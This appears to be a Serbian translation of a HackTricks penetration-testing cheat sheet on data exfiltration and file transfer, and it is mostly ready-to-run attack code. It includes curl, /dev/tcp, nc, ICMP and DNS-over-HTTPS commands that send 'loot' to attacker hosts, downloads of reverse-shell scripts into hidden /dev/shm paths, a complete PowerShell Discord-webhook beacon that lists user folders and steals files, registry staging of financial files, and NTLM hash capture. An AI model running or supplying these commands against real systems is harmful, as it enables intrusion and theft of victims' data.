# <span class="translation-source-anchor" id="exfiltration"></span>Ексфилтрација

{{#include ../banners/hacktricks-training.md}}

> [!TIP]
> За пример од почетка до краја о смештању украдених података у `C:\Users\Public` и њиховој ексфилтрацији помоћу Rclone-а ради опонашања легитимних резервних копија, погледајте поступак у наставку.

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/dll-hijacking/advanced-html-staged-dll-sideloading.md
{{#endref}}

## <span class="translation-source-anchor" id="commonly-whitelisted-domains-to-exfiltrate-information"></span>Често стављани на белу листу домени за ексфилтрацију информација

Погледајте [https://lots-project.com/](https://lots-project.com/) да бисте пронашли често стављане на белу листу домене који се могу злоупотребити

## <span class="translation-source-anchor" id="copypaste-base64"></span>Копирај\&налепи Base64

**Linux**

```bash
base64 -w0 <file> #Encode file
base64 -d file #Decode file
```

**Windows**

```
certutil -encode payload.dll payload.b64
certutil -decode payload.b64 payload.dll
```

## HTTP

**Linux**

```bash
wget 10.10.14.14:8000/tcp_pty_backconnect.py -O /dev/shm/.rev.py
wget 10.10.14.14:8000/tcp_pty_backconnect.py -P /dev/shm
curl 10.10.14.14:8000/shell.py -o /dev/shm/shell.py
fetch 10.10.14.14:8000/shell.py #FreeBSD
```

**Windows**

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64
bitsadmin /transfer transfName /priority high http://example.com/examplefile.pdf C:\downloads\examplefile.pdf

#PS
(New-Object Net.WebClient).DownloadFile("http://10.10.14.2:80/taskkill.exe","C:\Windows\Temp\taskkill.exe")
Invoke-WebRequest "http://10.10.14.2:80/taskkill.exe" -OutFile "taskkill.exe"
wget "http://10.10.14.2/nc.bat.exe" -OutFile "C:\ProgramData\unifivideo\taskkill.exe"

Import-Module BitsTransfer
Start-BitsTransfer -Source $url -Destination $output
#OR
Start-BitsTransfer -Source $url -Destination $output -Asynchronous
```

### <span class="translation-source-anchor" id="upload-files"></span>Отпремање датотека

- [**SimpleHttpServerWithFileUploads**](https://gist.github.com/UniIsland/3346170)
- [**SimpleHttpServer који исписује GET и POST захтеве (укључујући и заглавља)**](https://gist.github.com/carlospolop/209ad4ed0e06dd3ad099e2fd0ed73149)
- Python модул [uploadserver](https://pypi.org/project/uploadserver/):

```bash
# Listen to files
python3 -m pip install --user uploadserver
python3 -m uploadserver
# With basic auth:
# python3 -m uploadserver --basic-auth hello:world

# Send a file
curl -X POST http://HOST/upload -H -F 'files=@file.txt'
# With basic auth:
# curl -X POST http://HOST/upload -H -F 'files=@file.txt' -u hello:world
```

### <span class="translation-source-anchor" id="https-server"></span>**HTTPS сервер**

```python
# from https://gist.github.com/dergachev/7028596
# taken from http://www.piware.de/2011/01/creating-an-https-server-in-python/
# generate server.xml with the following command:
#    openssl req -new -x509 -keyout server.pem -out server.pem -days 365 -nodes
# run as follows:
#    python simple-https-server.py
# then in your browser, visit:
#    https://localhost:443

### PYTHON 2
import BaseHTTPServer, SimpleHTTPServer
import ssl

httpd = BaseHTTPServer.HTTPServer(('0.0.0.0', 443), SimpleHTTPServer.SimpleHTTPRequestHandler)
httpd.socket = ssl.wrap_socket (httpd.socket, certfile='./server.pem', server_side=True)
httpd.serve_forever()
###

### PYTHON3
from http.server import HTTPServer, BaseHTTPRequestHandler
import ssl

httpd = HTTPServer(('0.0.0.0', 443), BaseHTTPRequestHandler)
httpd.socket = ssl.wrap_socket(httpd.socket, certfile="./server.pem", server_side=True)
httpd.serve_forever()
###

### USING FLASK
from flask import Flask, redirect, request
from urllib.parse import quote
app = Flask(__name__)
@app.route('/')
def root():
    print(request.get_json())
    return "OK"
if __name__ == "__main__":
    app.run(ssl_context='adhoc', debug=True, host="0.0.0.0", port=8443)
###
```

### HTTP/3 / QUIC

Ако су контроле излазног саобраћаја подешене за проверу класичног **TCP/443** , али су попустљиве према **UDP/443**, наметање протокола **HTTP/3** може да усмери пренос преко **QUIC** -а уместо преко TLS-а преко TCP-а. Нападачка крајња тачка мора да има изворну подршку за HTTP/3 (на пример, обрнути прокси или крајња тачка за отпремање која већ оглашава `Alt-Svc: h3`).

```bash
# Strict: fail if QUIC/H3 is not available
curl --http3-only -T loot.7z https://attacker-h3.example/upload

# Opportunistic: prefer H3, but fall back to h2/h1 if QUIC fails
curl --http3 -T loot.7z https://attacker-h3.example/upload

# Learn the server's Alt-Svc advertisement and reuse it
curl --alt-svc /tmp/altsvc.cache https://attacker-h3.example/
curl --alt-svc /tmp/altsvc.cache -T loot.7z https://attacker-h3.example/upload
```

Истраживачки рад из 2025. (QUIC-Exfil) утврдио је да QUIC-ова шифрована заглавља и динамичке промене адресе могу да отежају откривање ексфилтрације на нивоу заштитног зида у поређењу са каналима заснованим на TLS-у или DNS-у, и представио метод са адресом коју преферира сервер, а који прикрива ексфилтрацију као миграцију везе на страни сервера.<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="pre-signed--delegated-object-storage-uploads"></span>Отпремање у складиште објеката помоћу унапред потписаних URL-ова / делегирањем

Када можете да генеришете или добијете краткотрајни **потписани URL**, жртви је потребан само уобичајени HTTPS клијент. Тиме се избегава инсталирање SDK-ова за облак или дуготрајних акредитива на рачунару.<sup>[[8]](#references)</sup> Ово такође може да се стопи са уобичајеним саобраћајем складишта објеката.

**Linux / macOS (унапред потписани AWS S3 `PUT`)**

```bash
curl -X PUT -T loot.7z \
  -H 'Content-Type: application/octet-stream' \
  'https://bucket.s3.amazonaws.com/case123/loot.7z?<presigned-query>'
```

**Windows PowerShell (унапред потписани AWS S3 `PUT`)**

```powershell
Invoke-WebRequest -Method Put -InFile .\loot.7z `
  -ContentType 'application/octet-stream' `
  -Uri $presignedUrl
```

**SAS URL za Azure Blob**

```bash
curl -X PUT --data-binary @loot.7z \
  -H 'x-ms-blob-type: BlockBlob' \
  -H 'Content-Type: application/octet-stream' \
  'https://acct.blob.core.windows.net/container/loot.7z?<sas>'
```

Notes:
- Унапред потписани URL-ови / SAS токени обично ограничавају **путању**, **HTTP метод** и **време истека**.<sup>[[8]](#references)[[10]](#references)</sup>
- За Azure Blob `Put Blob`, `x-ms-blob-type: BlockBlob` је обавезан.<sup>[[10]](#references)</sup>
- Овај образац добро функционише са `curl`, `Invoke-WebRequest` или било којим прилагођеним имплантом који може да пошаље сирови HTTPS `PUT` захтев.

### goshs

[goshs](https://github.com/patrickhener/goshs) је замена у облику једне бинарне датотеке за `python3 -m http.server`.<sup>[[4]](#references)</sup>
Подржава отпремање, преузимање, WebDAV, SFTP, SMB, TLS, аутентификацију, везе за дељење и функције за сарадњу ван опсега (DNS, SMTP, прикупљање NTLM хешева).<sup>[[4]](#references)</sup>

```bash
# Serve current directory on port 8000
goshs

# Serve with HTTPS (self-signed)
goshs -s -ss

# Serve with basic auth
goshs -b user:password

# Upload-only mode
goshs -uo

# Read-only mode
goshs -ro

# Capture SMB NTLM hashes
goshs -smb -smb-domain CORP

# DNS callback server
goshs -dns -dns-ip 10.10.10.10

# SMTP callback server
goshs -smtp -smtp-domain [REDACTED]

# Tunnel via localhost.run (no port forwarding needed)
goshs -tunnel
```

## <span class="translation-source-anchor" id="webhooks-discordslackteams-for-c2--data-exfiltration"></span>Веб-хукови (Discord/Slack/Teams) за C2 и ексфилтрацију података

Веб-хукови су HTTPS крајње тачке само за упис које прихватају JSON и опционалне делове датотека. Обично су дозвољени ка доменима поузданих SaaS услуга и не захтевају OAuth/API кључеве, што их чини корисним за једноставно слање сигнала и ексфилтрацију.<sup>[[5]](#references)[[6]](#references)</sup>

Ključne ideje:
- Крајња тачка: Discord користи https://discord.com/api/webhooks/<id>/<token>
- Пошаљите POST multipart/form-data са делом под називом payload_json који садржи {"content":"..."} и опционалним делом(овима) датотеке под називом file.
- Образац циклуса оператера: периодично слање сигнала -> извиђање директоријума -> циљана ексфилтрација датотека -> извоз извиђања -> пауза. HTTP 204 NoContent/200 OK потврђују испоруку.

PowerShell dokaz koncepta (Discord):

```powershell
# 1) Configure webhook and optional target file
$webhook = "https://discord.com/api/webhooks/YOUR_WEBHOOK_HERE"
$target  = Join-Path $env:USERPROFILE "Documents\SENSITIVE_FILE.bin"

# 2) Reuse a single HttpClient
$client = [System.Net.Http.HttpClient]::new()

function Send-DiscordText {
    param([string]$Text)
    $payload = @{ content = $Text } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($payload, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] text -> $($resp.StatusCode)"
}

function Send-DiscordFile {
    param([string]$Path, [string]$Name)
    if (-not (Test-Path $Path)) { return }
    $bytes = [System.IO.File]::ReadAllBytes($Path)
    $fileContent = New-Object System.Net.Http.ByteArrayContent(,$bytes)
    $fileContent.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse("application/octet-stream")
    $json = @{ content = ":package: file exfil: $Name" } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($json, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $mp.Add($fileContent, "file", $Name)
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] file $Name -> $($resp.StatusCode)"
}

# 3) Beacon/recon/exfil loop
$ctr = 0
while ($true) {
    $ctr++
    # Beacon
    $beacon = "━━━━━━━━━━━━━━━━━━`n:satellite: Beacon`n```User: $env:USERNAME`nHost: $env:COMPUTERNAME```"
    Send-DiscordText -Text $beacon

    # Every 2nd: quick folder listing
    if ($ctr % 2 -eq 0) {
        $dirs = @("Documents","Desktop","Downloads","Pictures")
        $acc = foreach ($d in $dirs) {
            $p = Join-Path $env:USERPROFILE $d
            $items = Get-ChildItem -Path $p -ErrorAction SilentlyContinue | Select-Object -First 3 -ExpandProperty Name
            if ($items) { "`n$d:`n - " + ($items -join "`n - ") }
        }
        Send-DiscordText -Text (":file_folder: **User Dirs**`n━━━━━━━━━━━━━━━━━━`n```" + ($acc -join "") + "```")
    }

    # Every 3rd: targeted exfil
    if ($ctr % 3 -eq 0) { Send-DiscordFile -Path $target -Name ([IO.Path]::GetFileName($target)) }

    # Every 4th: basic recon
    if ($ctr % 4 -eq 0) {
        $who = whoami
        $ip  = ipconfig | Out-String
        $tmp = Join-Path $env:TEMP "recon.txt"
        "whoami:: $who`r`nIPConfig::`r`n$ip" | Out-File -FilePath $tmp -Encoding utf8
        Send-DiscordFile -Path $tmp -Name "recon.txt"
    }

    Start-Sleep -Seconds 20
}
```

Notes:
- Слични обрасци важе и за друге платформе за сарадњу (Slack/Teams) које користе њихове долазне веб-хукове; прилагодите URL и JSON шему у складу с тим.
- За DFIR артефаката кеша Discord Desktop-а и опоравак веб-хукова/API-ја погледајте сродну страницу испод.<sup>[[7]](#references)</sup>

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/discord-cache-forensics.md
{{#endref}}

## <span class="translation-source-anchor" id="telegram-bot-api-file-upload"></span>Отпремање датотека преко Telegram Bot API-ја

Датотеке у припреми могу да се архивирају и пошаљу преко HTTPS-а у Telegram ћаскање помоћу методе Bot API-ја `sendDocument`. У наведеном случају овај канал је коришћен за ексфилтрацију архиве.<sup>[[16]](#references)[[17]](#references)</sup>

Пошиљаоцу су потребни важећи токен бота и одредишно ћаскање у које бот може да шаље поруке. Наведите ћаскање као `chat_id`, а локалну архиву као поље `document` у multipart/form-data захтеву. Хостовани API тренутно ограничава документе на 50 MB; проверите JSON поље `ok` да бисте разликовали успех од API грешке.<sup>[[18]](#references)</sup>

```bash
curl -sS -X POST "https://api.telegram.org/bot${BOT_TOKEN}/sendDocument" \
  -F "chat_id=${CHAT_ID}" \
  -F 'document=@./archive.zip'
```

## <span class="translation-source-anchor" id="registry-artifacts-as-a-return-channel"></span>Артефакти регистра као повратни канал

Када се код већ извршава у раднику за изградњу или документацију и може да се аутентификује на регистру пакета, сам регистар може да служи као повратни канал. У примерима GemStuffer, један корисни терет је направио **нови gem** са преузетим датотекама одговора и покушао да га отпреми преко RubyGems-а `/api/v1/gems`; други је уписао преузети одговор у `README.md`, уклонио његов учитавач `.yardopts`, и покушао да објави **нову верзију истог gem-а**. Ovo se razlikuje od kuke koja se pokreće tokom instalacije i zahteva važeće akreditive za objavljivanje i pristup registru preko odlazne veze.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

Druga varijanta koristila je **konfiguraciju webhookova registra kao skladište**, a ne kao odlazni povratni poziv. Kompresovala je odgovor pomoću zlib-a, kodirala ga u URL-bezbednom Base64 formatu, uklonila dopunu i podelila ga u numerisane URL segmente od najviše 220 znakova. Uz ključ kojem je dozvoljeno upravljanje webhookovima, `POST /api/v1/web_hooks` prihvata `gem_name` i `url`; `GET /api/v1/web_hooks.json` prikazuje sačuvane URL-ove za taj nalog. Numerisani segmenti i završni marker omogućavaju ovlašćenom čitaocu da rekonstruiše podatke. Host `example.com` u primeru bio je samo zamenski tekst unutar sačuvane vrednosti, a ne dokaz da je krajnja tačka C2 funkcionalna ili da je isporuka uspela.<sup>[[13]](#references)[[14]](#references)</sup>

```text
POST /api/v1/web_hooks   gem_name=<owned-gem>&url=https://example.com/A000/<chunk>/
GET  /api/v1/web_hooks.json   # read stored URLs using the same account's key
```

Za početnu putanju izvršavanja [YARD datoteke `.yardopts`](../pentesting-web/dependency-confusion.md#related-pattern-package-controlled-documentation-builds), kanal registra predstavlja samo mogućnost nakon izvršavanja. Uspešan `POST` ili naknadno dostupan artefakt mora se zasebno uočiti; navedeni uzorci uglavnom prikazuju pokušaje objavljivanja i registracije.<sup>[[12]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="windows-registry-values-for-staging-and-return"></span>Vrednosti Windows registra za privremeno smeštanje i povrat

Uz izvršavanje koda na Windows hostu i dozvolu za upis HKLM ključa, sadržaj datoteka može se privremeno smestiti u vrednosti `REG_SZ` umesto u zasebne datoteke. U opisanom postupku, PowerShell je izabrao do 40 datoteka prema ekstenziji i veličini, kodirao ih u Base64 i sačuvao originalnu putanju i kodirani sadržaj svake datoteke u numerisanoj vrednosti pod `HKLM:\SOFTWARE`. Upisao je i vrednost sa brojem. Ovo je **lokalno privremeno smeštanje**, a ne eksfiltracija koju obavlja sam registar; u izveštaju se opisuju zasebne SMB kopije i HTTP otpremanje.<sup>[[15]](#references)</sup>

Isti izveštaj opisuje zaseban pokušaj upotrebe rezervnih akreditiva koji je izvršen preko DCOM/CIM-a i koristio je Remote Registry za vraćanje rezultata iz `HKLM\SOFTWARE\VC31`. Ishod nije bio poznat. Skraćeni primer u nastavku prikazuje obrazac privremenog smeštanja finansijskih datoteka, a ne raniju putanju vraćanja.<sup>[[15]](#references)</sup>

```powershell
$files = Get-ChildItem '<share>' -Recurse -File | Where-Object {
    $_.Length -gt 0 -and $_.Length -lt 700KB -and
    $_.Extension -match '\.(txt|csv|xls|xlsx|pdf|docx)$'
} | Select-Object -First 40
$n = 0
foreach ($f in $files) {
    $n++
    $b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes($f.FullName))
    if ($b64.Length -lt 900000) {
        New-ItemProperty -Path HKLM:\SOFTWARE -Name ('FIN{0:D3}' -f $n) -Value ($f.FullName + '|' + $b64) -PropertyType String -Force | Out-Null
    }
}
New-ItemProperty -Path HKLM:\SOFTWARE -Name FINCOUNT -Value $n -PropertyType String -Force | Out-Null
```

Nazivi vrednosti su proizvoljni. U ovom obrascu, brojač se uvećava **pre** provere veličine kodiranog sadržaja. Opisani skript je takođe potiskivao greške pri upisu. Dakle, `FINCOUNT` beleži datoteke koje su uzete u obzir, ne nužno i vrednosti koje su upisane; proverite koje vrednosti zaista postoje.<sup>[[15]](#references)</sup> Za drugu putanju vraćanja, pogledajte [preuzimanje WMI izlaza pomoću Impacket-a](../windows-hardening/lateral-movement/wmiexec.md#impacket-wmi-output-retrieval).

## <span class="translation-source-anchor" id="rclone-cloudobject-storage-exfiltration"></span>Rclone (eksfiltracija u oblak/skladište objekata)

Savremeni operateri često **privremeno smeštaju ukradene podatke lokalno** , a zatim koriste [Rclone](https://rclone.org/) kako bi prenos izgledao kao uobičajen posao pravljenja rezervne kopije ili sinhronizacije. Praktičan obrazac je:

1. Uobičajeni udaljeni servis (`s3`, `webdav`, `drive`, `mega`, ...)
2. Omotač `crypt` kako bi **sadržaj i nazivi datoteka bili šifrovani na klijentskoj strani**
3. Opcioni omotač `chunker` ako dobavljač postavlja ograničenja veličine objekata ili želite manje jedinice za otpremanje

```bash
# 1) Create the storage backend remote (interactive)
rclone config              # ex: remote

# 2) Wrap it with client-side encryption
rclone config              # ex: secret -> remote:path

# 3) Optional: create a chunker overlay for large objects
rclone config              # ex: overlay -> secret:

# 4) Upload staged data
rclone copy /loot secret:$(hostname)-$(date +%F) \
  --transfers 2 --checkers 2 --bwlimit 4M
# If you created the chunker wrapper, upload to overlay:... instead
```

Notes:
- `crypt` može da šifruje i sadržaj i nazive datoteka.<sup>[[3]](#references)</sup>
- `chunker` transparentno deli velike datoteke i ponovo ih sastavlja prilikom preuzimanja.<sup>[[11]](#references)</sup>
- `rclone.conf` čuva tajne podatke za `crypt` u **zamagljenom** obliku, što ne pruža snažnu zaštitu podataka u mirovanju.<sup>[[3]](#references)</sup> Za kratkotrajne operacije, koristite namensku privremenu konfiguraciju i uklonite je nakon toga. Ako morate da ga čuvate duže, prednost dajte šifrovanom rukovanju konfiguracijom (`RCLONE_CONFIG_PASS` / `--password-command`) umesto da ostavite nezaštićen `rclone.conf` na disku.<sup>[[11]](#references)</sup>
- Ako se na odredištu već sinhronizuju **OneDrive**, **Google Drive** ili **Dropbox**, kopiranje ukradenih podataka u sinhronizovani direktorijum može da iskoristi već odobreni klijent, umesto da se ubacuje novi program za prenos.

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/local-cloud-storage.md
{{#endref}}

## FTP

### FTP server (Python)

```bash
pip3 install pyftpdlib
python3 -m pyftpdlib -p 21
```

### <span class="translation-source-anchor" id="ftp-server-nodejs"></span>FTP сервер (NodeJS)

```
sudo npm install -g ftp-srv --save
ftp-srv ftp://0.0.0.0:9876 --root /tmp
```

### <span class="translation-source-anchor" id="ftp-server-pure-ftp"></span>FTP сервер (pure-ftp)

```bash
apt-get update && apt-get install pure-ftp
```

```bash
#Run the following script to configure the FTP server
#!/bin/bash
groupadd ftpgroup
useradd -g ftpgroup -d /dev/null -s /etc ftpuser
pure-pwd useradd fusr -u ftpuser -d /ftphome
pure-pw mkdb
cd /etc/pure-ftpd/auth/
ln -s ../conf/PureDB 60pdb
mkdir -p /ftphome
chown -R ftpuser:ftpgroup /ftphome/
/etc/init.d/pure-ftpd restart
```

### <span class="translation-source-anchor" id="windows-client"></span>Klijent za **Windows**

```bash
#Work well with python. With pure-ftp use fusr:ftp
echo open 10.11.0.41 21 > ftp.txt
echo USER anonymous >> ftp.txt
echo anonymous >> ftp.txt
echo bin >> ftp.txt
echo GET mimikatz.exe >> ftp.txt
echo bye >> ftp.txt
ftp -n -v -s:ftp.txt
```

## SMB

Kali kao server

```bash
kali_op1> impacket-smbserver -smb2support kali `pwd` # Share current directory
kali_op2> smbserver.py -smb2support name /path/folder # Share a folder
#For new Win10 versions
impacket-smbserver -smb2support -user test -password test test `pwd`
```

Ili napravite SMB deljeni direktorijum **pomoću Sambe**:

```bash
apt-get install samba
mkdir /tmp/smb
chmod 777 /tmp/smb
#Add to the end of /etc/samba/smb.conf this:
[public]
    comment = Samba on Ubuntu
    path = /tmp/smb
    read only = no
    browsable = yes
    guest ok = Yes
#Start samba
service smbd restart
```

Windows

```bash
CMD-Wind> \\10.10.14.14\path\to\exe
CMD-Wind> net use z: \\10.10.14.14\test /user:test test #For SMB using credentials

WindPS-1> New-PSDrive -Name "new_disk" -PSProvider "FileSystem" -Root "\\10.10.14.9\kali"
WindPS-2> cd new_disk:
```

### goshs
[goshs](https://github.com/patrickhener/goshs) je alternativa u obliku jedne izvršne datoteke koja deli datoteke preko SMB-a i prikuplja NTLM heševe od klijenata koji se povežu.<sup>[[4]](#references)</sup>

```bash
# Start SMB server with NTLM hash capture
goshs -smb -smb-domain CORP

# Also works for plain HTTP file serving
goshs
```

## SCP

Napadač mora da ima pokrenut SSHd.

```bash
scp <username>@<Attacker_IP>:<directory>/<filename>
```

## SSHFS

Ako žrtva ima SSH, napadač može da montira direktorijum sa računara žrtve na svoj računar.

```bash
sudo apt-get install sshfs
sudo mkdir /mnt/sshfs
sudo sshfs -o allow_other,default_permissions <Target username>@<Target IP address>:<Full path to folder>/ /mnt/sshfs/
```

## NC

```bash
nc -lvnp 4444 > new_file
nc -vn <IP> 4444 < exfil_file
```

## /dev/tcp

### <span class="translation-source-anchor" id="download-file-from-victim"></span>Preuzimanje datoteke sa računara žrtve

```bash
nc -lvnp 80 > file #Inside attacker
cat /path/file > /dev/tcp/10.10.10.10/80 #Inside victim
```

### <span class="translation-source-anchor" id="upload-file-to-victim"></span>Otpremanje datoteke na računar žrtve

```bash
nc -w5 -lvnp 80 < file_to_send.txt # Inside attacker
# Inside victim
exec 6< /dev/tcp/10.10.10.10/4444
cat <&6 > file.txt
```

zahvaljujući **@BinaryShadow\_**

## **ICMP**

```bash
# To exfiltrate the content of a file via pings you can do:
xxd -p -c 4 /path/file/exfil | while read line; do ping -c 1 -p $line <IP attacker>; done
#This will 4bytes per ping packet (you could probably increase this until 16)
```

```python
from scapy.all import *
#This is ippsec receiver created in the HTB machine Mischief
def process_packet(pkt):
    if pkt.haslayer(ICMP):
        if pkt[ICMP].type == 0:
            data = pkt[ICMP].load[-4:] #Read the 4bytes interesting
            print(f"{data.decode('utf-8')}", flush=True, end="")

sniff(iface="tun0", prn=process_packet)
```

## <span class="translation-source-anchor" id="dns-over-https-doh"></span>DNS preko HTTPS-a (DoH)

Ako je klasični UDP/53 DNS promet upadljiv ili blokiran, a odlazni HTTPS je uglavnom dozvoljen, uobičajeni obrazac eksfiltracije putem DNS oznaka može da se prenese kroz **DoH** zahteve ka javnom razrešivaču. Neka svaka oznaka bude znatno kraća od DNS ograničenja od 63 bajta i koristite skup znakova bezbedan za DNS, kao što je Base32.

```bash
# Encode -> split into DNS-safe labels -> send via DoH
base32 -w0 /tmp/loot.bin | tr -d '=' | tr 'A-Z' 'a-z' | fold -w32 | \
  nl -nrz -w4 -s. | while read chunk; do
    curl --http2 -s \
      -H 'accept: application/dns-json' \
      "https://dns.google/resolve?name=${chunk}.exf.attacker.tld&type=TXT" \
      >/dev/null
  done
```

На ауторитативном DNS серверу за `exf.attacker.tld`, сортирајте упите према нумеричком префиксу и реконструишите Base32 ток. Тако се пренос одвија преко HTTPS-а до резолвера, а не преко класичног DNS-а на UDP/53.<sup>[[2]](#references)</sup>

За алате за двосмерно тунеловање кроз DNS (`iodine`, `dnscat2` итд.) погледајте [страницу о тунеловању](tunneling-and-port-forwarding.md).

## **SMTP**

Ако можете да шаљете податке SMTP серверу, можете да направите SMTP сервер за њихов пријем помоћу Python-а:

```bash
sudo python -m smtpd -n -c DebuggingServer :25
```

### goshs

[goshs](https://github.com/patrickhener/goshs) може брзо да покрене SMTP сервер за прихватање повратних е-порука током сценарија ексфилтрације ван опсега.<sup>[[4]](#references)</sup>

```bash
# Start SMTP callback server
goshs -smtp -smtp-domain [REDACTED]
```

Примљене е-поруке и повратни позиви приказују се директно у излазу терминала.
Може се комбиновати са DNS сервером за повратне позиве ради потпуног покривања ван опсега:

```bash
# DNS + SMTP combined
goshs -dns -dns-ip 10.10.10.10 -smtp -smtp-domain [REDACTED]
```

## TFTP

Подразумевано у XP-у и 2003-у (у другим верзијама мора се изричито додати током инсталације)

У Kali-ју **покрените TFTP сервер**:

```bash
#I didn't get this options working and I prefer the python option
mkdir /tftp
atftpd --daemon --port 69 /tftp
cp /path/tp/nc.exe /tftp
```

**TFTP сервер у Python-у:**

```bash
pip install ptftpd
ptftpd -p 69 tap0 . # ptftp -p <PORT> <IFACE> <FOLDER>
```

На **жртви** се повежите са Kali сервером:

```bash
tftp -i <KALI-IP> get nc.exe
```

## PHP

Преузмите датотеку помоћу PHP једнолинијске команде:

```bash
echo "<?php file_put_contents('nameOfFile', fopen('http://192.168.1.102/file', 'r')); ?>" > down2.php
```

## VBScript

```bash
Attacker> python -m SimpleHTTPServer 80
```

**Žrtva**

```bash
echo strUrl = WScript.Arguments.Item(0) > wget.vbs
echo StrFile = WScript.Arguments.Item(1) >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DEFAULT = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PRECONFIG = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DIRECT = 1 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PROXY = 2 >> wget.vbs
echo Dim http, varByteArray, strData, strBuffer, lngCounter, fs, ts >> wget.vbs
echo Err.Clear >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set http = CreateObject("WinHttp.WinHttpRequest.5.1") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("WinHttp.WinHttpRequest") >> wget.vbs
echo If http Is Nothing Then Set http =CreateObject("MSXML2.ServerXMLHTTP") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("Microsoft.XMLHTTP") >> wget.vbs
echo http.Open "GET", strURL, False >> wget.vbs
echo http.Send >> wget.vbs
echo varByteArray = http.ResponseBody >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set fs = CreateObject("Scripting.FileSystemObject") >> wget.vbs
echo Set ts = fs.CreateTextFile(StrFile, True) >> wget.vbs
echo strData = "" >> wget.vbs
echo strBuffer = "" >> wget.vbs
echo For lngCounter = 0 to UBound(varByteArray) >> wget.vbs
echo ts.Write Chr(255 And Ascb(Midb(varByteArray,lngCounter + 1, 1))) >> wget.vbs
echo Next >> wget.vbs
echo ts.Close >> wget.vbs
```

```bash
cscript wget.vbs http://10.11.0.5/evil.exe evil.exe
```

## Debug.exe

Програм `debug.exe` не омогућава само преглед бинарних датотека већ има и **могућност да их поново изгради из хексадецималног записа**. То значи да, ако му се зада хексадецимални запис бинарне датотеке, `debug.exe` може да генерише ту датотеку. Међутим, важно је напоменути да debug.exe има **ограничење: може да склапа датотеке величине до 64 KB**.<sup>[[1]](#references)</sup>

```bash
# Reduce the size
upx -9 nc.exe
wine exe2bat.exe nc.exe nc.txt
```

Затим копирајте и налепите текст у Windows командну линију и направиће се датотека под називом nc.exe.

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Пренос датотека у Windows](https://chryzsh.gitbooks.io/pentestbook/content/transfering_files_to_windows.html)
- [2] [Google Public DNS — DNS преко HTTPS-а (DoH)](https://developers.google.com/speed/public-dns/docs/doh)
- [3] [Позадински систем `crypt` за Rclone](https://rclone.org/crypt/)
- [4] [goshs](https://github.com/patrickhener/goshs)
- [5] [Discord као C2 и кеширани докази који остају](https://www.pentestpartners.com/security-blog/discord-as-a-c2-and-the-cached-evidence-left-behind/)
- [6] [Discord веб-хукови – извршавање веб-хука](https://discord.com/developers/docs/resources/webhook#execute-webhook)
- [7] [Discord форензички пакет (парсер кеша)](https://github.com/jwdfir/discord_cache_parser)
- [8] [Отпремање објеката помоћу унапред потписаних URL адреса – Amazon S3](https://docs.aws.amazon.com/AmazonS3/latest/userguide/PresignedUrlUploadObject.html)
- [9] [QUIC-Exfil: Искоришћавање функције QUIC-а за адресу коју преферира сервер ради извођења напада на ексфилтрацију података](https://arxiv.org/abs/2505.05292)
- [10] [Put Blob (REST API) – Azure Storage](https://learn.microsoft.com/en-us/rest/api/storageservices/put-blob)
- [11] [Документација за Rclone](https://rclone.org/docs/#configuration-encryption)
- [12] [RubyHack – истрага RubyGems-а и RubyDoc-а](https://www.rubyhack.ai/)
- [13] [JFrog Security Research – анализа GemStuffer-а](https://research.jfrog.com/post/gemstuffer-openai-rubygems)
- [14] [RubyGems.org API – методе за гемове и веб-хукове](https://guides.rubygems.org/rubygems-org-api/)
- [15] [Bitdefender – 3AM напада европске школе](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)
- [16] [Virus Bulletin – Gorbag: Орци на граници (бела књига)](https://virusbulletin.com/uploads/pdf/conference/vb2026/papers/Gorbag-Orcs-at-the-border.pdf)
- [17] [ESET Research – Gorbag: Орци на граници прикупљају обавештајне податке из Украјине](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)
- [18] [Telegram Bot API – sendDocument](https://core.telegram.org/bots/api#senddocument)
